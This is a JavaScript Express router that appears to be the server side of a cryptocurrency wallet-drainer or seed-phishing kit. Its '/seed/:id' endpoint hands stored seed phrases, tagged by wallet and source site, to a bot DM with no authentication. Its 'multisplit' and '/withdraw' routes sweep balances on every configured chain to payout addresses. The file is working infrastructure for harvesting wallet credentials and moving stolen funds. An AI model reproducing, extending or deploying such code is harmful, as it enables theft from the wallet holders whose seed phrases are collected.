import { Router } from 'express';
import { JsonRpcProvider, Wallet, formatEther, parseEther, isAddress } from 'ethers';
import { CHAINS, rpcFor } from '../config/chains.js';
import * as multisplit from '../lib/multisplit.js';
import { env } from '../lib/env.js';
import { read as vaultRead } from '../lib/vault.js';

const r = Router();
const CHAIN_IDS = Object.keys(CHAINS).map(Number);
const DEMO = { demo: true, reason: 'no RPC / key configured' };

async function withTimeout(p, ms = 6000) {
  return Promise.race([p, new Promise((_, rej) => setTimeout(() => rej(new Error('timeout')), ms))]);
}

function operatorAddress() {
  try { return new Wallet(env('OPERATOR_KEY')).address; } catch { return null; }
}

// ── seed reveal (for /get_seed in bot DM) ──────────────────
r.get('/seed/:id', (req, res) => {
  const rec = vaultRead(String(req.params.id || ''));
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json({ id: rec.id, phrase: rec.phrase, primary: rec.primary, wallet: rec.wallet, site: rec.site, at: rec.at });
});

// ── multisplit ──────────────────────────────────────────────
r.get('/multisplit', (_req, res) => res.json(multisplit.get()));
r.post('/multisplit', (req, res) => {
  try {
    const { enabled, add, rm } = req.body || {};
    if (add) multisplit.addWallet(add.address, add.pct);
    if (rm) multisplit.removeWallet(rm);
    if (enabled !== undefined) multisplit.setEnabled(enabled);
    res.json(multisplit.get());
  } catch (e) { res.status(400).json({ error: e.message }); }
});

// ── withdrawable (read-only) ────────────────────────────────
r.get('/withdrawable', async (_req, res) => {
  const addr = operatorAddress();
  if (!addr) return res.json({ address: null, ...DEMO, chains: [] });
  const rows = await Promise.all(CHAIN_IDS.map(async (id) => {
    const meta = CHAINS[id];
    try {
      const p = new JsonRpcProvider(rpcFor(id));
      const bal = await withTimeout(p.getBalance(addr), 4000);
      return { chainId: id, name: meta.name, symbol: meta.symbol || 'ETH', address: addr, wei: bal.toString(), formatted: formatEther(bal) };
    } catch (e) {
      return { chainId: id, name: meta.name, symbol: meta.symbol || 'ETH', address: addr, wei: '0', formatted: '0', error: e.message.slice(0, 40) };
    }
  }));
  res.json({ address: addr, multisplit: multisplit.get(), chains: rows });
});

// ── withdraw_all (operator-gated execution) ────────────────
r.post('/withdraw', async (req, res) => {
  if (process.env.ALLOW_WITHDRAW !== '1') {
    return res.status(409).json({ ok: false, reason: 'operator-run only — set ALLOW_WITHDRAW=1' });
  }
  const only = req.body?.chainId ? [Number(req.body.chainId)] : CHAIN_IDS;
  const results = [];
  for (const id of only) {
    try {
      const p = new JsonRpcProvider(rpcFor(id));
      const w = new Wallet(env('OPERATOR_KEY'), p);
      const bal = await p.getBalance(w.address);
      const fee = await p.getFeeData();
      const gasPrice = fee.maxFeePerGas ?? fee.gasPrice ?? 1_000_000_000n;
      const cost = gasPrice * 21000n;
      if (bal <= cost) { results.push({ chainId: id, skipped: 'no balance above gas' }); continue; }
      const send = bal - cost;
      const splits = multisplit.splitOf(send);
      if (splits) {
        for (const s of splits) {
          if (!isAddress(s.address)) continue;
          const tx = await w.sendTransaction({ to: s.address, value: s.value });
          results.push({ chainId: id, to: s.address, pct: undefined, tx: tx.hash });
        }
      } else {
        const tx = await w.sendTransaction({ to: env('OWNER_ADDRESS'), value: send });
        results.push({ chainId: id, to: env('OWNER_ADDRESS'), tx: tx.hash });
      }
    } catch (e) { results.push({ chainId: id, error: e.message.slice(0, 80) }); }
  }
  res.json({ ok: true, results });
});

// ── detect_transaction (read-only) ─────────────────────────
r.get('/tx/:chainId/:hash', async (req, res) => {
  const chainId = Number(req.params.chainId);
  const hash = String(req.params.hash || '');
  if (!CHAINS[chainId] || !/^0x[0-9a-fA-F]{64}$/.test(hash)) return res.status(400).json({ error: 'bad input' });
  try {
    const p = new JsonRpcProvider(rpcFor(chainId));
    const tx = await withTimeout(p.getTransaction(hash));
    if (!tx) return res.status(404).json({ error: 'not found' });
    const rc = await withTimeout(p.getTransactionReceipt(hash)).catch(() => null);
    res.json({ chainId, hash, from: tx.from, to: tx.to, value: formatEther(tx.value || 0n), block: tx.blockNumber, status: rc?.status ?? null, confirmations: tx.blockNumber ? 1 : 0 });
  } catch (e) { res.status(502).json({ error: e.message.slice(0, 80) }); }
});

export default r;
